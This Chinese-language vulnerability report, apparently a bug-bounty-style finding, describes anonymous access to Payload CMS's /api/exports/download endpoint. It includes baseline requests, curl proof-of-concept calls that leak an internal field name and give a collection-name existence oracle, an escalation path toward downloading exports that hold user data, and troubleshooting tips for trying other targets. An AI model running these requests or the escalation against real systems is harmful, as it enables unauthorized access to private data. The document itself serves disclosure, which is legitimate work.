# Payload CMS /api/exports/download 匿名免鉴权直达业务层（内部 schema 回显 + collectionSlug 存在性 oracle）

> 目标形态：Payload CMS（响应带 `x-powered-by: Next.js, Payload`、`via: Caddy`）+ `plugin-import-export` 的机件端点 `POST /api/exports/download`。

## 前置条件
- 无需任何凭据 / 会话 / Cookie，纯匿名外网可复现；只需能直连 CMS 主机 443。
- 建议先确认源站是真实 Payload 后端且探测期间状态稳定（跑校准锚点，见下）。

## 校准与对照基线（先跑，排除 CDN 缓存 / 通配假阳性）
| 请求 | 期望 |
|---|---|
| `GET /api/globals/site-settings`（Accept: application/json） | 200，固定字节数与 md5 在探测期间不变（校准锚点） |
| `GET /api/exports`（Accept: application/json，Origin: <站点域>） | 403 / 70B ACL 掩码（与 `GET /api/users` 逐字节同形）→ exports 集合 REST 读面被严控 |
| `GET /api/zzz9nope` | 404 Route not found（校准锚点） |
| `POST /api/plugin-seo/zzz9nope123` | 404 / 68B Route not found（排除路径通配） |

关键点：`exports` 是 `/api/access` 集合矩阵**之外**的隐藏集合 —— REST 读面 403 但自定义下载端点零门，这就是缺口。

## 漏洞本体
```
# 1) 服务端注入字段泄露（data 位置类型不符 → 报出它自己往里写的字段名 userID）
curl -s -k --noproxy '*' -X POST "https://<cms-host>/api/exports/download" \
  -H "Content-Type: application/json" -H "Accept: application/json" \
  -H "Origin: https://<site-origin>" \
  --data '{"data":123}'
→ HTTP 400, 74B
{"errors":[{"message":"Cannot create property 'userID' on number '123'"}]}

# 2) collectionSlug 存在性 oracle（handler 执行到真实配置比对）
curl -s -k --noproxy '*' -X POST "https://<cms-host>/api/exports/download" \
  -H "Content-Type: application/json" \
  --data '{"data":{"userID":123,"collectionSlug":"zzz9nope"}}'
→ HTTP 400, 67B
{"errors":[{"message":"Collection with slug zzz9nope not found."}]}
```

## 判据
- 匿名 POST 未被任何 401/403 鉴权门拦截，直接返回**字段级业务错误** → 越门进入 handler 业务层。
- 报错内容是服务端自己的注入字段名（`userID`）与集合查找逻辑（`Collection with slug ... not found.`）→ 内部 schema / 配置语义泄露。
- 同集合 REST 读面 403 对照 → 证明是「逐端点鉴权挂载不一致」，不是整站开放。
- 稳定性：步骤 1 原样重放两次响应逐字节全等（md5 一致），非瞬时态。
- `Collection with slug <X> not found.` 可当**已注册集合名存在性 oracle**用（存在 → 进下一层校验/进入导出；不存在 → 上述文案）。

## 影响与边界（如实）
- 坐实：匿名越门进入业务层 + 内部 schema 回显 + collectionSlug 存在性 oracle（直指调账 / 后台出款的数据面）。响应带 `cf-cache-status: DYNAMIC`、`x-powered-by: Next.js, Payload` → 源站真实业务层，非 CDN 伪造。
- **未坐实**：未实际触发导出文件生成（受「零合法业务体」纪律约束）。若匿名可投合法 `data` 结构（`data.userID` 由服务端注入，暗示客户端只需给 `collectionSlug` 等少数字段），则可能对任意已配置集合（含 ACL 严控的矩阵外集合）发起导出下载，影响升级至 high/critical。
- 升级验证路径：补 `data` 为对象、只给 `collectionSlug=<真实集合>`，观察是否返回导出任务/文件链接；一旦能拉到含用户数据的导出文件即升级。

## 失败时的常见原因
- 403 / 70B：打成了 `GET /api/exports`（REST 读面本来就被 ACL 掩码），必须是 `POST /api/exports/download`。
- 404 Route not found：插件未安装 / 该端点未注册（换目标或换版本）。
- 200 + HTML：打到前端 SPA 或 CDN fallback，不是 CMS API 主机。
- 400 报错文案不同：payload 版本差异导致注入字段名不同，继续按「报错是否泄露内部字段/集合名」判定。
- Origin 头缺失有时不影响，但带上站点域更贴近真实前端调用。